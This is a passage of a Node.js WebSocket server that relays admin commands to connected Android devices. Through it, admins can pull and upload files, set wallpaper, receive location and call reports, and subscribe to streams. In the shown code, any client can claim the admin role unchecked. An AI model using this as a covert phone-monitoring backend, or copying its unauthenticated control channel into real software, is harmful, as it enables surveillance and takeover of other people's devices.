        path: url.searchParams.get('path'), offset: rng ? rng.start : 0, len: rng ? rng.len : -1 }));
    } catch (_) {
      clearTimeout(t.timer); transfers.delete(tid);
      return json(res, 410, { err: 'gone' });
    }
    return;
  }

  if ((path === '/api/up' || path === '/api/wall') && req.method === 'POST') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });
    const tid = nextTid(), cid = nextCid();
    const isWall = path === '/api/wall';
    const name = isWall ? 'wall_in_' + Date.now() + '.jpg' : safeName(url.searchParams.get('name'));
    const dir = isWall ? url.searchParams.get('dir') : url.searchParams.get('path');
    const t = { res, kind: isWall ? 'wall' : 'up', deviceId: d.id, timer: null };
    transfers.set(tid, t);
    const arm = () => {
      clearTimeout(t.timer);
      t.timer = setTimeout(() => {
        if (!transfers.has(tid)) return;
        transfers.delete(tid);
        try { json(res, 504, { err: 'upload timeout' }); } catch (_) {}
      }, 30000);
    };
    arm();
    try {
      d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_put', tid, path: dir, name }));
    } catch (_) {
      transfers.delete(tid); clearTimeout(t.timer);
      return json(res, 410, { err: 'gone' });
    }
    streamUp(d, tid, req, arm, ok => {
      clearTimeout(t.timer);
      if (!ok) {
        const x = transfers.get(tid);
        if (x) { transfers.delete(tid); try { json(res, 410, { err: 'gone' }); } catch (_) {} }
        return;
      }
      if (alive(d.ws)) {
        try { d.ws.send(JSON.stringify({ type: 'cmd', id: cid, cmd: 'file_put_end', tid })); }
        catch (_) {
          const x = transfers.get(tid);
          if (x) { transfers.delete(tid); try { json(res, 410, { err: 'gone' }); } catch (_) {} }
        }
        t.timer = setTimeout(() => {
          const x = transfers.get(tid);
          if (!x) return;
          transfers.delete(tid);
          try { json(res, 504, { err: 'no confirm' }); } catch (_) {}
        }, 60000);
      }
    });
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('404');
});

/* ---------------- WS ---------------- */
const wss = new WebSocketServer({
  server, path: '/ws', maxPayload: 32 * 1024 * 1024,
  perMessageDeflate: false, clientTracking: true
});

wss.on('connection', ws => {
  ws.role = null; ws.sub = null; ws.alive = true;
  ws.on('pong', () => { ws.alive = true; });

  ws.on('message', (data, isBinary) => {
    if (isBinary) return onBinary(ws, data);
    let m;
    try { m = JSON.parse(data.toString()); } catch (_) { return; }
    if (m.type === 'hello') return onHello(ws, m);
    if (m.type === 'ping') { if (alive(ws)) ws.send('{"type":"pong"}'); return; }
    if (m.type === 'sub') { ws.sub = m.id; return; }
    if (m.type === 'cmd') return onCmd(ws, m);
    if (m.type === 'res' || m.type === 'loc' || m.type === 'call') return onRes(ws, m);
    if (m.type === 'file_meta' || m.type === 'file_err' || m.type === 'file_end' ||
        m.type === 'file_put_done') return onFile(ws, m);
  });

  ws.on('close', () => {
    admins.delete(ws);
    stopOrphanStreams(ws);
    if (ws.role !== 'device' || !ws.deviceId) return;
    const d = devices.get(ws.deviceId);
    if (d && d.ws === ws) {
      d.online = false; d.ws = null; d.lastSeen = Date.now();
      pushDevices(); pushStatus(d.id, false);
    }
    for (const [tid, t] of transfers) {
      if (t.deviceId !== ws.deviceId) continue;
      clearTimeout(t.timer);
      if (t.kind === 'dl') {
        if (t.started) { try { t.res.end(); } catch (_) {} }
        else { try { json(t.res, 504, { err: 'device gone' }); } catch (_) {} }
      } else { try { json(t.res, 410, { err: 'gone' }); } catch (_) {} }
      transfers.delete(tid);
    }
  });
  ws.on('error', () => {});
});

function onHello(ws, m) {
  if (m.role === 'device') {
    const id = String(m.id || '').slice(0, 64) || crypto.randomBytes(8).toString('hex');
    const old = devices.get(id);
    if (old && old.ws && old.ws !== ws) { try { old.ws.close(); } catch (_) {} }
    let info = m.info || {};
    if (JSON.stringify(info).length > MAX_INFO) {
      info = { model: info.model, android: info.android, sdk: info.sdk, batt: info.batt };
    }
    ws.role = 'device'; ws.deviceId = id;
    devices.set(id, { id, info, ws, online: true, lastSeen: Date.now() });
    if (alive(ws)) ws.send(JSON.stringify({ type: 'welcome', id }));
    pushDevices(); pushStatus(id, true);
    return;
  }
  if (m.role === 'admin') {
    ws.role = 'admin'; admins.add(ws);
    if (alive(ws)) ws.send(JSON.stringify({ type: 'devices', list: deviceList() }));
  }
}

function onCmd(ws, m) {
  if (ws.role !== 'admin') return;
  const d = devices.get(m.device);
  if (!d || !d.online || !alive(d.ws)) {
    if (alive(ws)) ws.send(JSON.stringify({ type: 'res', id: m.id, ok: false, err: 'offline' }));
    return;
  }
  ws.sub = m.device;
  if (START_KIND[m.cmd]) addStream(ws, m.device, START_KIND[m.cmd]);
  if (STOP_KIND[m.cmd]) delStream(ws, m.device, STOP_KIND[m.cmd]);
  try { d.ws.send(JSON.stringify({ type: 'cmd', id: m.id, cmd: m.cmd, ...(m.args || {}) })); } catch (_) {}
}

function onRes(ws, m) {
  if (ws.role !== 'device') return;
  const s = JSON.stringify(m);
  for (const a of admins) {
    if (a.sub === ws.deviceId && alive(a) && a.bufferedAmount < HIGH) { try { a.send(s); } catch (_) {} }
  }
}

function onBinary(ws, data) {
  if (ws.role === 'device') {
    if (data.length < 5) return;
    const type = String.fromCharCode(data[0]);
    const tid = data.readUInt32BE(1);
    if (type === 'F') {
      const t = transfers.get(tid);
      if (t && t.kind === 'dl' && t.deviceId === ws.deviceId) {
        try { t.res.write(data.subarray(5)); } catch (_) {}
      }
      return;
    }
    for (const a of admins) {
      if (a.sub === ws.deviceId && alive(a) && a.bufferedAmount < HIGH) { try { a.send(data); } catch (_) {} }
    }
    return;
  }
  if (ws.role === 'admin') {
    const d = devices.get(ws.sub);
    if (d && alive(d.ws)) { try { d.ws.send(data); } catch (_) {} }
  }
}

function onFile(ws, m) {
  const t = transfers.get(m.tid);
  if (!t) return;
  if (ws.deviceId && t.deviceId && ws.deviceId !== t.deviceId) return;

  if (m.type === 'file_meta') {
    if (t.started || t.res.writableEnded) { transfers.delete(m.tid); return; }
    t.started = true;
    clearTimeout(t.timer);
    const total = Number(m.size || 0), start = Number(m.start || 0), len = Number(m.len || 0);
    let code = 200, from = 0, to = Math.max(0, total - 1);
    if (t.rng) {
      from = Math.min(start, Math.max(0, total - 1));
      to = len > 0 ? Math.min(total - 1, from + len - 1) : total - 1;
      code = 206;
    }
    const headers = {
      'Content-Type': t.mime, 'Cache-Control': 'no-store', 'Accept-Ranges': 'bytes',
      'Content-Disposition': (t.inline ? 'inline' : 'attachment') + '; ' + dispName(t.name)
    };
    if (code === 206) {
      headers['Content-Range'] = 'bytes ' + from + '-' + to + '/' + total;
      headers['Content-Length'] = String(Math.max(0, to - from + 1));
    } else if (total > 0) headers['Content-Length'] = String(total);
    try { t.res.writeHead(code, headers); } catch (_) {}
    return;
  }
  if (m.type === 'file_err') {
    clearTimeout(t.timer); transfers.delete(m.tid);
    try { if (t.started) t.res.end(); else { t.res.statusCode = 404; t.res.end('not found'); } } catch (_) {}
    return;
  }
  if (m.type === 'file_end') {
    clearTimeout(t.timer); transfers.delete(m.tid);
    try { t.res.end(); } catch (_) {}
    return;
  }
  if (m.type === 'file_put_done') {
    clearTimeout(t.timer); transfers.delete(m.tid);
    if (t.kind === 'wall' && m.ok && m.path) {
      const d = devices.get(t.deviceId);
      if (d && alive(d.ws)) {
        try { d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'wallpaper_set', path: m.path })); } catch (_) {}
      }
      try { json(t.res, 200, { ok: true }); } catch (_) {}
      return;
    }
    try { json(t.res, 200, { ok: !!m.ok }); } catch (_) {}
  }
}

setInterval(() => {
  const now = Date.now();
  for (const [id, d] of devices) {
    if (!d.online && now - d.lastSeen > OFFLINE_TTL) devices.delete(id);
  }
  for (const ws of wss.clients) {
    if (ws.alive === false) { try { ws.terminate(); } catch (_) {} continue; }
    ws.alive = false;
    try { ws.ping(); } catch (_) {}
  }
}, 30000);

server.listen(PORT, () => console.log('phcpw on ' + PORT + (TOKEN ? ' (token)' : ' (open)')));